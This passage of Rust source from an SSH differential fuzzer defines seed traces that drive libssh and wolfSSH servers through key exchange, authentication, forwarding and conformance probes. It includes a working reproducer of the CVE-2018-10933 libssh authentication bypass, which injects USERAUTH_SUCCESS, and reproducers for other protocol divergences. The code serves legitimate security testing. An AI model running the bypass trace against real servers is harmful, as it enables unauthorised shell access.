            (@enc_key), (@iv), (@mac_key), (fn_u32_0), (fn_u32_3))
    };
    let auth_req = term! {
        fn_encrypt_packet_ctr(
            (fn_user_auth_request((fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_password),
                                  (fn_password_auth_data((fn_password_attacker_authorized))))),
            (@enc_key), (@iv), (@mac_key), (fn_u32_2), (fn_u32_4))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            InputAction::new_step(server, term! { @svc_req }),
            InputAction::new_step(server, term! { @auth_req }),
        ],
        ..Default::default()
    }
}

// ── Seed: CVE-2018-10933 authentication bypass (client attacker) ──────────────
//
// The fuzzer (client) completes the KEX, then — instead of authenticating —
// injects an SSH_MSG_USERAUTH_SUCCESS (a message a server should never accept)
// followed by a channel open. A libssh server vulnerable to CVE-2018-10933
// wrongly transitions to the authenticated state on the stray USERAUTH_SUCCESS
// and then accepts the channel open, with NO authentication method. An
// authenticated state without an approved credential is what the entity-authentication
// invariant S1 checks (`violation.rs`).
// A patched server ignores/rejects the stray message and never completes.
pub fn seed_client_attacker_auth_bypass(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_raw = term! { (server, 0)[None]/RawSshMessage };
    let server_banner_id = term! { fn_banner_id((@server_banner_raw)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };
    let our_kexinit = term! {
        fn_kex_init(
            (fn_placeholder_16bytes),
            ((server, 0)[None]/KexAlgorithms),
            ((server, 0)[None]/SignatureSchemes),
            ((server, 0)[None]/EncryptionAlgorithms),
            ((server, 1)[None]/EncryptionAlgorithms),
            ((server, 0)[None]/MacAlgorithms),
            ((server, 1)[None]/MacAlgorithms),
            ((server, 0)[None]/CompressionAlgorithms),
            ((server, 1)[None]/CompressionAlgorithms),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let enc_key = term! { fn_derive_enc_key_c2s((@shared), (@exch_hash), (fn_session_id_from_hash((@exch_hash)))) };

    // The bypass: inject USERAUTH_SUCCESS (seqno 3), then a channel open (4).
    let bypass = term! {
        fn_encrypt_packet((fn_user_auth_success), (@enc_key), (fn_u32_3))
    };
    let chan_open = term! {
        fn_encrypt_packet(
            (fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_u32_1), (fn_u32_2),
                             (fn_empty_bytes_vec))),
            (@enc_key), (fn_u32_4))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            InputAction::new_step(server, term! { @bypass }),
            InputAction::new_step(server, term! { @chan_open }),
        ],
        ..Default::default()
    }
}

// ── Seed: client attacker, PUBLIC KEY auth over AES-256-GCM (both vendors) ────
//
// Like seed_client_attacker_pubkey but over the AES-GCM record layer, so it
// completes on wolfSSH (which lacks chacha20-poly1305) as well as libssh. This
// is the cross-vendor baseline for comparing whom each server authenticated.

/// TCP/IP forwarding flow (RFC 4254 §7; issue #1047 items 2-4): publickey-A auth,
/// then a `tcpip-forward` global request + a `direct-tcpip` channel open, BOTH
/// accepted by both stacks (shared `ssh_creds_forward_authorized` boundary; wolfSSH
/// `FwdCb` + libssh global-request/message callbacks reach the ACCEPT path).
///
/// REGISTERED in the differential corpus. It is post-filter 0-diff: the single
/// genuine wolfSSH deviation it triggers — the REQUEST_SUCCESS bound-port echo for
/// a non-zero requested port — is permanently shadowed
/// (`is_fwd_reqsuccess_port_echo_diff`; wolfSSL/wolfssh#1246). This
/// gives the forwarding accept path real campaign coverage; any OTHER forwarding
/// divergence (accept-vs-reject, another changed message, a non-port-echo
/// response_data delta) is NOT shadowed and surfaces as an objective.
pub fn seed_client_attacker_forwarding(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };
    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    // tcpip-forward global request (counter 2). Uses a VALID port (22) so both
    // stacks parse the same value (0x10000 overflows uint16 inconsistently).
    let fwd_req = term! {
        fn_global_request((fn_request_tcpip_forward), (fn_true),
                          (fn_tcpip_forward_data((fn_addr_localhost), (fn_port_ssh))))
    };
    // direct-tcpip channel open (counter 3). Both harnesses now accept an
    // authorized direct-tcpip: wolfSSH via FwdCb LOCAL_SETUP, libssh via the
    // message-callback fallback (cb_message). Gated on the same forwarding
    // allow-list, so any divergence here is a real library difference.
    let direct = term! {
        fn_channel_open((fn_channel_type_direct_tcpip), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_direct_tcpip_data((fn_addr_localhost), (fn_port_ssh),
                                               (fn_addr_localhost), (fn_port_ssh))))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &fwd_req),
            OutputAction::new_step(server), // REQUEST_SUCCESS
            // Both stacks now accept an authorized direct-tcpip (wolfSSH FwdCb,
            // libssh message-callback fallback). The residual divergence is a
            // genuine wolfSSH behaviour: it echoes the bound port in
            // REQUEST_SUCCESS even for a non-zero requested port, contrary to
            // RFC 4254 §7.1 (port reply only for a port-0 dynamic request); libssh
            // omits it.
            sealed_step(&keys, &direct),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
        ],
        ..Default::default()
    }
}

/// Item-1 probe (issue #1047): negotiate a classic modular-DH KEX
/// (diffie-hellman-group14-sha256) and send `SSH_MSG_KEXDH_INIT` with an
/// OUT-OF-RANGE exchange value `e` (here e = 0). RFC 4253 §8: `e` MUST be in
/// [1, p-1] and an out-of-range value MUST fail the exchange. A stack that only
/// length-checks `e` computes and returns a KEXDH_REPLY; a stack that range-checks
/// (wolfSSL enforces [2, p-2]) fails. Short pre-KEX-completion probe — no keys are
/// derived (the exchange is expected to fail on a compliant stack).
///
/// NOT registered in any corpus (diverges by design; callable reproducer only).
pub fn seed_client_attacker_dh_bad_exponent(server: AgentName) -> Trace<SshProtocolTypes> {
    // Client KEXINIT offering ONLY diffie-hellman-group14-sha256 so both stacks
    // negotiate classic modular DH (both advertise it after uniformise).
    let our_kexinit = term! {
        fn_kex_init(
            (fn_placeholder_16bytes),
            (fn_kex_algos((fn_namelist_1((fn_algo_dh_group14_sha256))))),
            (fn_sig_schemes((fn_namelist_append((fn_namelist_1((fn_algo_rsa_sha2_512))), (fn_algo_rsa_sha2_256))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (fn_false)
        )
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            // KEXDH_INIT with e = 0 (out of range).
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_dh_init((fn_dh_exponent_zero)))) },
            ),
            OutputAction::new_step(server), // KEXDH_REPLY
        ],
        ..Default::default()
    }
}

/// Item-6 positive control (issue #1047): a password-CHANGE USERAUTH_REQUEST
/// (RFC 4252 §8: boolean TRUE + old-password + new-password) presenting the
/// CORRECT current password, over the same aes256-gcm handshake as
/// `seed_client_attacker_full_aesgcm`. Measured 0-diff on the evaluated pair
/// (libssh0114, wolfssh150): BOTH stacks parse and accept the change-request as
/// ordinary password auth (neither routes it to a distinct password-change
/// handler / SSH_MSG_USERAUTH_PASSWD_CHANGEREQ path). libssh still does (it
/// skips the flag and never reads the new password). wolfSSH 1.6.0 does not:
/// password changes are unsupported, so it rejects the request (USERAUTH_FAILURE,
/// without calling the auth callback, hence no authentication claim), and the
/// seed differs between libssh and wolfSSH 1.6.0.
///
/// The wire oracle judges the change semantics: libssh's
/// USERAUTH_SUCCESS to the change request is UA6 ("Password change claimed", a conformance
/// finding acknowledged for libssh in `tools/general/acknowledged.tsv`). The wolfSSH harness
/// refuses a change request where an older wolfSSH shows it to the application, as an application
/// with a fixed allow-list must. So the seed diverges on every wolfSSH build, and it moved from the
/// differential corpus to `divergent_seeds`, where it stays the positive control for the message
/// format and the baseline the mutator explores from.
pub fn seed_client_attacker_passwd_change(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };
    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    // password-CHANGE: current password as "old", a new password. change=TRUE.
    let auth_req = term! {
        fn_user_auth_request((fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_password),
                             (fn_password_change_auth_data((fn_password_attacker_authorized), (fn_password_long))))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
        ],
        ..Default::default()
    }
}

/// An honest keyboard-interactive login (RFC 4256). After the SERVICE_ACCEPT, a
/// "keyboard-interactive" USERAUTH_REQUEST; the server's INFO_REQUEST (one prompt, the libssh
/// harness's); the user's password as the one response; the server's USERAUTH_SUCCESS.
///
/// Divergent (`divergent_seeds`): a wolfSSH build without keyboard-interactive refuses the
/// request. It is the honest
/// baseline the fuzzer mutates from (the order, the number and the content of the responses); it
/// triggers nothing by itself.
pub fn seed_client_attacker_kbdint(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };
    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let auth_req = term! {
        fn_user_auth_request((fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_keyboard_interactive),
                             (fn_kbdint_auth_data))
    };
    let response = term! { fn_info_response((fn_password_attacker_authorized)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // INFO_REQUEST
            sealed_step(&keys, &response),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
        ],
        ..Default::default()
    }
}

/// Item-7 probe (issue #1047): after NEWKEYS, BEFORE authenticating, inject an
/// unknown/high-numbered SSH message (type 250, "reserved for private use") via the
/// new `fn_msg_unknown_highnumber` primitive. RFC 4253 §11.4 says the peer MUST
/// reply SSH_MSG_UNIMPLEMENTED; a lax stack bare-closes. The differential compares
/// the two stacks' handling of an unrecognised pre-auth message, which campaign
/// objectives had only reached incidentally, post-auth.
///
/// NOT registered in any corpus: it diverges by design (kept as a callable
/// reproducer / regression fixture, like `seed_client_attacker_bad_service`). Run
/// `differential-execute libssh0114-asan wolfssh150-asan <trace>` to observe.
pub fn seed_client_attacker_unknown_msg(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };
    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);

    // First post-NEWKEYS packet (counter 0): an unknown/high-numbered message.
    let unknown = term! { fn_msg_unknown_highnumber };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &unknown),
            OutputAction::new_step(server), // UNIMPLEMENTED
        ],
        ..Default::default()
    }
}

/// MINIMAL REPRODUCER for the USERAUTH service-name divergence (RFC 4252 §5; fixed
/// upstream in wolfSSH 0068d52e). Identical to `seed_client_attacker_pubkey_aesgcm`
/// (userAttackerAuthorized and its key, valid signature) EXCEPT the USERAUTH_REQUEST
/// service-name field is `"ssh-userauth"` instead of `"ssh-connection"` — changed
/// in BOTH the request and the signed blob, so the signature is valid over the
/// bogus service. libssh 0.11.4 rejects it (`messages.c:819` strict
/// `strcmp(service,"ssh-connection")`); wolfSSH accepts it (`internal.c:8352`
/// parses but never validates the service). This isolates the fuzzer-found class
/// (3 fuzzer traces mutated this same field to 3 different garbage values) to a
/// single deliberate change, as a permanent regression fixture.
///
/// NOT registered in any corpus (see the NOTE in `create_corpus`): it is a
/// NON-LEGIT trace that diverges by design, kept only as a callable reproducer for
/// the finding. `#![allow(dead_code)]` (ssh/mod.rs) permits the unregistered
/// `pub fn`. To reproduce: call this, run `differential-execute libssh0114-asan
/// wolfssh150-asan <trace>` — wolfSSH yields UserAuthSuccess, libssh UserAuthFailure.
pub fn seed_client_attacker_bad_service(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };
    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    // The ONLY change vs the honest pubkey seed: service = fn_ssh_userauth
    // ("ssh-userauth") instead of fn_ssh_connection — signed AND sent, so the
    // signature is valid over the wrong service name.
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_userauth), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized),
            (fn_ssh_userauth),
            (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };
    let chan_req = term! {
        fn_channel_request((fn_channel_id_0), (fn_channel_exec), (fn_true),
                           (fn_exec_payload((fn_exec_command_userauth))))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &chan_req),
            OutputAction::new_step(server), // CHANNEL_SUCCESS
        ],
        ..Default::default()
    }
}

pub fn seed_client_attacker_pubkey_aesgcm(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();
    let key_s2c = keys.open_key();
    let iv_s2c = keys.open_iv();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized),
            (fn_ssh_connection),
            (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    // Channel traffic after auth — also pumps extra progress() iterations, which
    // wolfSSH's single-step accept() needs to finish processing the auth.
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };
    // The channel the server confirmed (its sender_channel), read from its decrypted
    // CHANNEL_OPEN_CONFIRMATION: the CHANNEL_REQUEST addresses it (RFC 4254 §5.1).
    let chan = term! { fn_s2c_confirmation_sender_channel(((server, *)/RawSshMessageFlight), (@key_s2c), (@iv_s2c)) };
    let chan_req = term! {
        fn_channel_request((@chan), (fn_channel_exec), (fn_true),
                           (fn_exec_payload((fn_exec_command_userauth))))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &chan_req),
            OutputAction::new_step(server), // CHANNEL_SUCCESS
        ],
        ..Default::default()
    }
}

/// `seed_client_attacker_pubkey_aesgcm` with OpenSSH's host-bound publickey method (`PROTOCOL`
/// §2.5): the attacker logs in to its own account with a request bound
/// to the host key the server presented. A server must reject a request bound to another host key
/// (UA7). libssh 0.12 serves the method; wolfSSH and earlier libssh refuse it (USERAUTH_FAILURE),
/// hence the `with-divergent` corpus.
pub fn seed_client_attacker_pubkey_hostbound(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
